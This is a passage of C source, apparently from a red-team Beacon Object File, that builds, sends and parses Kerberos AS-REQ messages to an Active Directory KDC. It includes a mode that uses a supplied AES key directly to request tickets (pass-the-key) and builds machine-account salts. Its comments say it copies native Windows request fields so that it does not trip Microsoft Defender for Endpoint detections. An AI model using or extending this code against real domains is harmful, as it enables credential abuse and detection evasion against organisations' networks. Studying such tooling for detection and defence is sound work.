        int r = g_api.pRecv(s, (char*)response->data + rcv, (int)(respLen - rcv), 0);
        if (r <= 0) {
            g_api.pClosesocket(s);
            DgbBufFree(response);
            return FALSE;
        }
        rcv += r;
    }

    g_api.pClosesocket(s);
    return TRUE;
}


//kdc network communication - public api

BOOL DgbKdcSendRequest(
    const DGB_BUFFER* request,
    const wchar_t* domain,
    const wchar_t* kdcHost,
    DGB_BUFFER* response)
{
    DGB_DBG("[DGB] kdc: send-request begin");
    DgbBufClear(response);
    if (!request || request->length == 0) return FALSE;

    //resolve KDC host: override > DsGetDcName(domain) > LOGONSERVER
    wchar_t host[260] = {0};
    const char* source = "?";
    if (!get_kdc_host(domain, kdcHost, host, 260, &source)) {
        DGB_ERR(
            "[DGB] as-req: no KDC address (DC locator and LOGONSERVER both unavailable, no kdc: override)");
        return FALSE;
    }

    //resolve hostname
    uint32_t kdcIp = 0;
    if (!resolve_kdc(host, &kdcIp)) {
        DGB_ERR(
            "[DGB] as-req: cannot resolve KDC '%ls' in DNS", host);
        return FALSE;
    }

    //resolved KDC endpoint + how it was found - once per run, verbose only
    //(the curated non-verbose output shows stage results, not transport detail)
    if (!g_dgbKdcLinePrinted) {
        g_dgbKdcLinePrinted = 1;
        DGB_DBG("[DGB] as-req: KDC %ls resolved to %u.%u.%u.%u:88 (source: %s)",
            host,
            kdcIp & 0xFF, (kdcIp >> 8) & 0xFF, (kdcIp >> 16) & 0xFF, (kdcIp >> 24) & 0xFF,
            source);
    }

    //try UDP first
    DGB_DBG("[DGB] kdc: attempting UDP");
    if (kdc_send_udp(request, kdcIp, response)) {
        DGB_DBG("[DGB] kdc: UDP reply, %d bytes", response->length);
        return TRUE;
    }
    DGB_DBG("[DGB] kdc: UDP unsuccessful - attempting TCP");

    //fallback to TCP
    BOOL tcpOk = kdc_send_tcp(request, kdcIp, response);
    DGB_DBG("[DGB] kdc: TCP result=%d length=%d", tcpOk, response->length);
    if (!tcpOk) {
        DGB_ERR(
            "[DGB] as-req: KDC %u.%u.%u.%u:88 did not answer (UDP timed out and TCP connect failed - filtered or unreachable?)",
            kdcIp & 0xFF, (kdcIp >> 8) & 0xFF, (kdcIp >> 16) & 0xFF, (kdcIp >> 24) & 0xFF);
    }
    return tcpOk;
}

BOOL DgbKdcSendRequestTcp(
    const DGB_BUFFER* request,
    const wchar_t* domain,
    const wchar_t* kdcHost,
    DGB_BUFFER* response)
{
    DgbBufClear(response);
    if (!request || request->length == 0) return FALSE;

    //resolve KDC host
    wchar_t host[260] = {0};
    const char* source = "?";
    if (!get_kdc_host(domain, kdcHost, host, 260, &source)) {
        return FALSE;
    }

    //resolve hostname
    uint32_t kdcIp = 0;
    if (!resolve_kdc(host, &kdcIp)) {
        return FALSE;
    }

    return kdc_send_tcp(request, kdcIp, response);
}


//helper: parse krb-error error-code from raw der

static int parse_kerb_error_code(const uint8_t* buf, uint32_t len)
{
    if (!buf || len < 2) return -1;

    const uint8_t* p = buf;
    const uint8_t* end = buf + len;

    //skip [APPLICATION 30] wrapper (0x7E)
    if (*p == 0x7E) {
        uint8_t tag; uint32_t hdr, vlen;
        if (!ber_peek_tlv(p, len, 0, &tag, &hdr, &vlen)) return -1;
        p += hdr;
        end = p + vlen;
    }

    //skip SEQUENCE
    if (p < end && *p == 0x30) {
        uint8_t tag; uint32_t hdr, vlen;
        if (!ber_peek_tlv(p, end - p, 0, &tag, &hdr, &vlen)) return -1;
        p += hdr;
        end = p + vlen;
    }

    //find [6] error-code
    while (p < end) {
        if ((end - p) < 2) break;
        uint8_t tag = *p;
        uint32_t off = 1;
        uint32_t fldLen = 0;
        if (!ber_read_len(p, end - p, &off, &fldLen)) break;

        if (tag == 0xA6) {  // error-code [6]
            const uint8_t* inner = p + off;
            uint32_t innerLen = fldLen;
            if (inner < end && inner[0] == 0x02) {  //iNTEGER
                uint32_t ioff = 1;
                uint32_t ilen = 0;
                if (ber_read_len(inner, innerLen, &ioff, &ilen) && ilen > 0 && ilen <= 4) {
                    int code = 0;
                    for (uint32_t i = 0; i < ilen; ++i) {
                        code = (code << 8) | inner[ioff + i];
                    }
                    return code;
                }
            }
        }

        p += off + fldLen;
    }

    return -1;
}


//helper: build pa-pac-request

static BOOL build_pa_pac_request(BOOL includePac, DGB_BUFFER* out)
{
    KERB_PA_PAC_REQUEST req = {0};
    req.include_pac = includePac ? 1 : 0;
    return DgbKrbEncodePaPacRequest(&req, out);
}


//kerberos error code names (RFC 4120 / MS-KILE) for operator-facing output

static const char* krb_err_str(int code)
{
    switch (code) {
    case 6:  return "KDC_ERR_C_PRINCIPAL_UNKNOWN (no such account - verify domain and name)";
    case 7:  return "KDC_ERR_S_PRINCIPAL_UNKNOWN (the account has no such SPN)";
    case 14: return "KDC_ERR_ETYPE_NOSUPP (the KDC would not accept the requested encryption type)";
    case 18: return "KDC_ERR_CLIENT_REVOKED (account disabled or locked out)";
    case 23: return "KDC_ERR_KEY_EXPIRED (the password has expired)";
    case 24: return "KDC_ERR_PREAUTH_FAILED (incorrect password - or salt)";
    case 25: return "KDC_ERR_PREAUTH_REQUIRED";
    case 37: return "KRB_AP_ERR_SKEW (clock out of sync with the KDC)";
    case 52: return "KRB_ERR_RESPONSE_TOO_BIG";
    case 60: return "KRB_ERR_GENERIC";
    case 68: return "KDC_ERR_POLICY (KDC policy refused the request)";
    default: return NULL;
    }
}


//helper: build pa-enc-timestamp

static BOOL build_pa_enc_timestamp(
    int etype,
    const DGB_BUFFER* ltk,
    DGB_BUFFER* out)
{
    DgbBufClear(out);

    //build timestamp structure
    KERB_ENCRYPTED_TIMESTAMP ts = {0};
    get_current_kerb_time(&ts.timestamp);
    ts.bit_mask = 0;  //no optional usec
    ts.usec = 0;

    //encode timestamp to DER
    DGB_BUFFER tsDer = {0};
    if (!DgbKrbEncodeEncryptedTimestamp(&ts, &tsDer)) {
        DGB_DBG("[DGB] pa-enc-ts: timestamp encode unsuccessful");
        return FALSE;
    }

    //encrypt with key usage 1 (PA-ENC-TIMESTAMP)
    DGB_BUFFER cipher = {0};
    if (!DgbKrbEncrypt(etype, KU_AsReqPaEncTimestamp, ltk, &tsDer, &cipher)) {
        DGB_DBG("[DGB] pa-enc-ts: timestamp encrypt unsuccessful");
        DgbBufFree(&tsDer);
        return FALSE;
    }
    DgbBufFree(&tsDer);

    //build EncryptedData structure
    KERB_ENCRYPTED_DATA ed = {0};
    ed.encryption_type = etype;
    ed.bit_mask = 0;  //no kvno
    ed.cipher_text.length = cipher.length;
    ed.cipher_text.value = cipher.data;

    BOOL ok = DgbKrbEncodeEncryptedData(&ed, out);
    DgbBufFree(&cipher);

    return ok;
}


//helper: build as-req

static BOOL build_as_request(
    const char* realm,
    const char* cname,
    int etype,
    const DGB_BUFFER* paPacReq,
    const DGB_BUFFER* paEncTs,
    DGB_BUFFER* out)
{
    DgbBufClear(out);
    BOOL ok = FALSE;

    //build preauth data linked list
    KERB_KDC_REQUEST_preauth_data_Element* paHead = NULL;
    KERB_KDC_REQUEST_preauth_data_Element* paTail = NULL;

    KERB_KDC_REQUEST_BODY body = {0};

    //add PA-ENC-TIMESTAMP first (type 2)
    if (paEncTs && paEncTs->length > 0) {
        KERB_KDC_REQUEST_preauth_data_Element* node =
            (KERB_KDC_REQUEST_preauth_data_Element*)LocalAlloc(LMEM_FIXED | LMEM_ZEROINIT,
                sizeof(KERB_KDC_REQUEST_preauth_data_Element));
        if (!node) goto cleanup;
        node->next = NULL;
        node->value.preauth_data_type = 2;  //pA-ENC-TIMESTAMP
        node->value.preauth_data.length = paEncTs->length;
        node->value.preauth_data.value = (uint8_t*)LocalAlloc(LMEM_FIXED, paEncTs->length);
        if (!node->value.preauth_data.value) {
            LocalFree(node);
            goto cleanup;
        }
        MSVCRT$memcpy(node->value.preauth_data.value, paEncTs->data, paEncTs->length);
        if (!paHead) paHead = node;
        else paTail->next = node;
        paTail = node;
    }

    //add PA-PAC-REQUEST (type 128)
    if (paPacReq && paPacReq->length > 0) {
        KERB_KDC_REQUEST_preauth_data_Element* node =
            (KERB_KDC_REQUEST_preauth_data_Element*)LocalAlloc(LMEM_FIXED | LMEM_ZEROINIT,
                sizeof(KERB_KDC_REQUEST_preauth_data_Element));
        if (!node) goto cleanup;
        node->next = NULL;
        node->value.preauth_data_type = 128;  //pA-PAC-REQUEST
        node->value.preauth_data.length = paPacReq->length;
        node->value.preauth_data.value = (uint8_t*)LocalAlloc(LMEM_FIXED, paPacReq->length);
        if (!node->value.preauth_data.value) {
            LocalFree(node);
            goto cleanup;
        }
        MSVCRT$memcpy(node->value.preauth_data.value, paPacReq->data, paPacReq->length);
        if (!paHead) paHead = node;
        else paTail->next = node;
        paTail = node;
    }

    //kDCOptions: native windows = forwardable | renewable | canonicalize |
    //renewable-ok = 0x40810010; legacy (tool-shaped) = 0x40800010
    {
        static const uint8_t kdcOptsNative[4] = {0x40, 0x81, 0x00, 0x10};
        static const uint8_t kdcOptsLegacy[4] = {0x40, 0x80, 0x00, 0x10};
        body.kdc_options.length = 32;
        body.kdc_options.value = (uint8_t*)LocalAlloc(LMEM_FIXED, 4);
        if (!body.kdc_options.value) goto cleanup;
        MSVCRT$memcpy(body.kdc_options.value,
            g_dgbLegacyAsreq ? kdcOptsLegacy : kdcOptsNative, 4);
    }

    //client name (if provided)
    if (cname && *cname) {
        body.bit_mask |= KERB_KDC_REQUEST_BODY_client_name_present;
        body.client_name.name_type = 1;  //nT-PRINCIPAL

        KERB_PRINCIPAL_NAME_name_string_Element* cn =
            (KERB_PRINCIPAL_NAME_name_string_Element*)LocalAlloc(LMEM_FIXED | LMEM_ZEROINIT,
                sizeof(KERB_PRINCIPAL_NAME_name_string_Element));
        if (!cn) goto cleanup;
        cn->next = NULL;
        uint32_t cnLen = MSVCRT$strlen(cname);
        cn->value = (char*)LocalAlloc(LMEM_FIXED, cnLen + 1);
        if (!cn->value) {
            LocalFree(cn);
            goto cleanup;
        }
        MSVCRT$memcpy(cn->value, cname, cnLen);
        cn->value[cnLen] = '\0';
        body.client_name.name_string = cn;
    }

    //realm (as passed - caller uppercases; native sends the realm uppercase
    //in both the realm field and the krbtgt sname component)
    {
        uint32_t realmLen = MSVCRT$strlen(realm);
        body.realm = (char*)LocalAlloc(LMEM_FIXED, realmLen + 1);
        if (!body.realm) goto cleanup;
        MSVCRT$memcpy(body.realm, realm, realmLen + 1);
    }

    //server name: krbtgt/realm
    body.bit_mask |= KERB_KDC_REQUEST_BODY_server_name_present;
    body.server_name.name_type = 2;  //nT-SRV-INST
    {
        KERB_PRINCIPAL_NAME_name_string_Element* sn1 =
            (KERB_PRINCIPAL_NAME_name_string_Element*)LocalAlloc(LMEM_FIXED | LMEM_ZEROINIT,
                sizeof(KERB_PRINCIPAL_NAME_name_string_Element));
        if (!sn1) goto cleanup;
        KERB_PRINCIPAL_NAME_name_string_Element* sn2 =
            (KERB_PRINCIPAL_NAME_name_string_Element*)LocalAlloc(LMEM_FIXED | LMEM_ZEROINIT,
                sizeof(KERB_PRINCIPAL_NAME_name_string_Element));
        if (!sn2) {
            LocalFree(sn1);
            goto cleanup;
        }
        sn1->value = (char*)LocalAlloc(LMEM_FIXED, 7);
        if (!sn1->value) {
            LocalFree(sn2);
            LocalFree(sn1);
            goto cleanup;
        }
        MSVCRT$memcpy(sn1->value, "krbtgt", 7);
        sn1->next = sn2;

        uint32_t realmLen = MSVCRT$strlen(body.realm);
        sn2->value = (char*)LocalAlloc(LMEM_FIXED, realmLen + 1);
        if (!sn2->value) {
            LocalFree(sn1->value);
            LocalFree(sn2);
            LocalFree(sn1);
            goto cleanup;
        }
        MSVCRT$memcpy(sn2->value, body.realm, realmLen + 1);
        sn2->next = NULL;

        body.server_name.name_string = sn1;
    }

    //time fields
    get_current_kerb_time(&body.endtime);
    add_hours_to_time(&body.endtime, 10);  // +10 hours

    body.bit_mask |= KERB_KDC_REQUEST_BODY_renew_until_present;
    get_current_kerb_time(&body.renew_until);
    add_hours_to_time(&body.renew_until, 24 * 7);  // +7 days

    //nonce - random 32-bit like kerberos.dll (legacy: tickcount-derived)
    if (g_dgbLegacyAsreq) {
        body.nonce = (int32_t)(g_api.pGetTickCount() ^ 0x6B657262);
    } else {
        uint32_t n32 = 0;
        DgbGenRandom((uint8_t*)&n32, sizeof(n32));
        body.nonce = (int32_t)n32;
    }
    if (body.nonce == 0) {
        //never emit a constant nonce: an RNG failure fails the request
        DGB_ERR( "[DGB] AS-REQ: RNG failure (zero nonce)");
        goto cleanup;
    }

    //encryption types. native windows 10/11/2022 list (DES disabled by
    //default): aes256, aes128, rc4, rc4-exp, rc4-old-exp - the sparse
    //single-etype tool list is an MDE analytic trigger. key mode offers ONLY
    //the supplied key's etype: the AS-REP enc-part etype comes from the offer
    //intersection and must stay decryptable with that key
    {
        static const int32_t nativeEtypes[] = { 18, 17, 23, 24, -135 };
        BOOL singleEtype = g_dgbLegacyAsreq || (g_dgbKeyMode != DGB_KEYMODE_NONE);
        uint32_t nEt = singleEtype ? 1 : (uint32_t)(sizeof(nativeEtypes) / sizeof(nativeEtypes[0]));
        KERB_KDC_REQUEST_BODY_encryption_type_Element* etTail = NULL;
        for (uint32_t e = 0; e < nEt; e++) {
            KERB_KDC_REQUEST_BODY_encryption_type_Element* etNode =
                (KERB_KDC_REQUEST_BODY_encryption_type_Element*)LocalAlloc(LMEM_FIXED | LMEM_ZEROINIT,
                    sizeof(KERB_KDC_REQUEST_BODY_encryption_type_Element));
            if (!etNode) goto cleanup;
            etNode->value = singleEtype ? etype : nativeEtypes[e];
            etNode->next = NULL;
            if (!body.encryption_type) body.encryption_type = etNode;
            else etTail->next = etNode;
            etTail = etNode;
        }
    }

    //build request
    {
        KERB_KDC_REQUEST req = {0};
        req.version = 5;
        req.message_type = 10;  //aS-REQ

        if (paHead) {
            req.bit_mask |= KERB_KDC_REQUEST_preauth_data_present;
            req.preauth_data = paHead;
        }
        req.request_body = body;

        //encode
        ok = DgbKrbEncodeAsRequest(&req, out);
    }

cleanup:
    //free all LocalAlloc'd members (encoder copied the data it needed)
    while (paHead) {
        KERB_KDC_REQUEST_preauth_data_Element* next = paHead->next;
        if (paHead->value.preauth_data.value) LocalFree(paHead->value.preauth_data.value);
        LocalFree(paHead);
        paHead = next;
    }
    if (body.kdc_options.value) LocalFree(body.kdc_options.value);
    {
        KERB_PRINCIPAL_NAME_name_string_Element* cn = body.client_name.name_string;
        while (cn) {
            KERB_PRINCIPAL_NAME_name_string_Element* next = cn->next;
            if (cn->value) LocalFree(cn->value);
            LocalFree(cn);
            cn = next;
        }
    }
    if (body.realm) LocalFree(body.realm);
    {
        KERB_PRINCIPAL_NAME_name_string_Element* sn = body.server_name.name_string;
        while (sn) {
            KERB_PRINCIPAL_NAME_name_string_Element* next = sn->next;
            if (sn->value) LocalFree(sn->value);
            LocalFree(sn);
            sn = next;
        }
    }
    {
        KERB_KDC_REQUEST_BODY_encryption_type_Element* et = body.encryption_type;
        while (et) {
            KERB_KDC_REQUEST_BODY_encryption_type_Element* next = et->next;
            LocalFree(et);
            et = next;
        }
    }

    return ok;
}


//as-req probe 

BOOL DgbKrbProbeAsReq(
    const wchar_t* realm,
    const wchar_t* username,
    const wchar_t* password,
    const wchar_t* kdcOverride,
    BOOL includePac,
    AS_REQ_RESULT* result)
{
    MSVCRT$memset(result, 0, sizeof(AS_REQ_RESULT));
    result->kind = ASREQ_NET_ERROR;

    DGB_DBG("[DGB] as-req: probe begin");

    //1 Build salt (machine account: UPPER-REALM + "host" + hostname.lower +
    //"." + realm.lower - MS-KILE rule)
    wchar_t salt[512] = {0};
    DgbKrbBuildSalt(realm, username, salt, 512);
    wcscpy_safe(result->saltUsed, 256, salt);

    DGB_DBG("[DGB] as-req: principal salt=%ls", salt);

    //2 Long-term key. key mode (aes128:/aes256:): the supplied key material
    //IS the LTK - no string2key; the etype is forced to match the key.
    //otherwise derive (AES256, AES128, then RC4 - rc4 hashPassword is the
    //NT hash via MD4 and ignores salt/iterations)
    int etype = 18;  //aES256
    int iters = 4096;
    DGB_BUFFER ltk = {0};

    if (g_dgbKeyMode != DGB_KEYMODE_NONE) {
        etype = (g_dgbKeyMode == DGB_KEYMODE_AES128) ? 17 : 18;
        iters = 0;
        DgbBufInit(&ltk, g_dgbKeyLen);
        DgbBufAppend(&ltk, g_dgbKeyBytes, g_dgbKeyLen);
        if (ltk.length != g_dgbKeyLen) {
            DGB_ERR( "[DGB] as-req: could not allocate the key-mode key buffer");
            result->kind = ASREQ_ENCODE_ERROR;
            return FALSE;
        }
        DGB_DBG("[DGB] as-req: key mode active - supplied key in use (mode=%d etype=%d len=%u)",
            g_dgbKeyMode, etype, g_dgbKeyLen);
    } else if (!DgbKrbHashPassword(etype, password, salt, iters, &ltk)) {
        etype = 17;  //aES128
        if (!DgbKrbHashPassword(etype, password, salt, iters, &ltk)) {
            etype = 23;  //rC4-HMAC-MD5
            if (!DgbKrbHashPassword(etype, password, salt, 0, &ltk)) {
                DGB_ERR(
                    "[DGB] as-req: key derivation unsuccessful (cryptdll AES256/AES128/RC4 missing?)");
                result->kind = ASREQ_ENCODE_ERROR;
                return FALSE;
            }
        }
    }

    DGB_DBG("[DGB] as-req: long-term key derived (etype=%d len=%d)", etype, ltk.length);

    //3 Build PA-ENC-TIMESTAMP
    DGB_BUFFER paEncTs = {0};
    if (!build_pa_enc_timestamp(etype, &ltk, &paEncTs)) {
        DGB_ERR(
            "[DGB] as-req: could not build PA-ENC-TIMESTAMP (timestamp encrypt via cryptdll)");
        DgbBufFree(&ltk);
        result->kind = ASREQ_ENCODE_ERROR;
        return FALSE;
    }

    DGB_DBG("[DGB] as-req: PA-ENC-TIMESTAMP ready (%d bytes)", paEncTs.length);

    //4 Build PA-PAC-REQUEST
    DGB_BUFFER paPacReq = {0};
    if (includePac) {
        build_pa_pac_request(TRUE, &paPacReq);
    }

    //5 Convert realm/username to ASCII uppercase
    char realmA[256] = {0};
    char cnameA[128] = {0};
    wcs_to_ascii(realm, realmA, sizeof(realmA));
    wcs_to_ascii(username, cnameA, sizeof(cnameA));

    //uppercase realm
    for (int i = 0; realmA[i]; i++) {
        if (realmA[i] >= 'a' && realmA[i] <= 'z') realmA[i] -= 32;
    }

    //6 Build AS-REQ
    DGB_BUFFER asreq = {0};
    if (!build_as_request(realmA, cnameA, etype, &paPacReq, &paEncTs, &asreq)) {
        DGB_ERR( "[DGB] as-req: DER encode unsuccessful");
        DgbBufFree(&ltk);
        DgbBufFree(&paEncTs);
        DgbBufFree(&paPacReq);
        result->kind = ASREQ_ENCODE_ERROR;
        return FALSE;
    }

    DGB_DBG("[DGB] as-req: request encoded (%d bytes)", asreq.length);

    //free preauth buffers now (they've been copied into asreq)
    DgbBufFree(&ltk);
    DgbBufFree(&paEncTs);
    DgbBufFree(&paPacReq);

    //7 Send to KDC (domain drives DsGetDcName discovery when no override)
    DGB_DBG("[DGB] as-req: dispatching to the KDC");

    DGB_BUFFER response = {0};
    if (!DgbKdcSendRequest(&asreq, realm, kdcOverride, &response)) {
        DGB_DBG("[DGB] as-req: KDC send unsuccessful");
        DgbBufFree(&asreq);
        result->kind = ASREQ_NET_ERROR;
        return FALSE;
    }

    DGB_DBG("[DGB] as-req: KDC reply, %d bytes", response.length);

    //8 Check for error code 52 (RESPONSE_TOO_BIG) - retry with TCP
    if (response.length > 0) {
        int errCode = parse_kerb_error_code(response.data, response.length);
        if (errCode == 52) {
            DGB_DBG("[DGB] as-req: KRB_ERR_RESPONSE_TOO_BIG - resending over TCP");
            DgbBufFree(&response);

            //reuse the same AS-REQ, just send via TCP
            if (!DgbKdcSendRequestTcp(&asreq, realm, kdcOverride, &response)) {
                DgbBufFree(&asreq);
                result->kind = ASREQ_NET_ERROR;
                return FALSE;
            }
        }
    }

    DgbBufFree(&asreq);

    //9 Parse response
    if (response.length > 0 && response.data[0] == 0x6B) {
        //aS-REP (tag 0x6B = APPLICATION 11)
        DGB_DBG("[DGB] as-req: AS-REP received");
        result->kind = ASREQ_SUCCESS;
        DgbBufCopy(&result->rawRepDer, &response);
        DgbBufFree(&response);
        return TRUE;
    }

    //check if it's a Kerberos error
    if (response.length > 0 && response.data[0] == 0x7E) {
        //kRB-ERROR (tag 0x7E = APPLICATION 30) - always surface the code
        int errCode = parse_kerb_error_code(response.data, response.length);
        const char* errName = krb_err_str(errCode);
        if (errName) {
            DGB_ERR( "[DGB] as-req: KRB-ERROR %d (%s)", errCode, errName);
        } else {
            DGB_ERR( "[DGB] as-req: KRB-ERROR %d (RFC 4120)", errCode);
        }
        if (errCode == 14) {
            //ETYPE_NOSUPP is policy, not construction - name the actionable
            //cause instead of leaving a bare code
            BeaconPrintf(CALLBACK_ERROR,
                "[DGB] as-req: the etype was refused by policy: the offered etype is disabled "
                "on the KDC (patched DCs refuse RC4 by default) or excluded by "
                "the account's msDS-SupportedEncryptionTypes. authenticate with an account "
                "using AES keys via plaintext or an aes128:/aes256: key");
        }
        result->kind = ASREQ_KERB_ERROR;
        result->kerbErrorCode = errCode;
        DgbBufFree(&response);
        return FALSE;
    }

    DGB_ERR( "[DGB] as-req: unrecognised KDC response tag=0x%02X len=%d (neither AS-REP nor KRB-ERROR)",
                 response.length > 0 ? response.data[0] : 0, response.length);
    DgbBufFree(&response);
    result->kind = ASREQ_NET_ERROR;
    return FALSE;
}
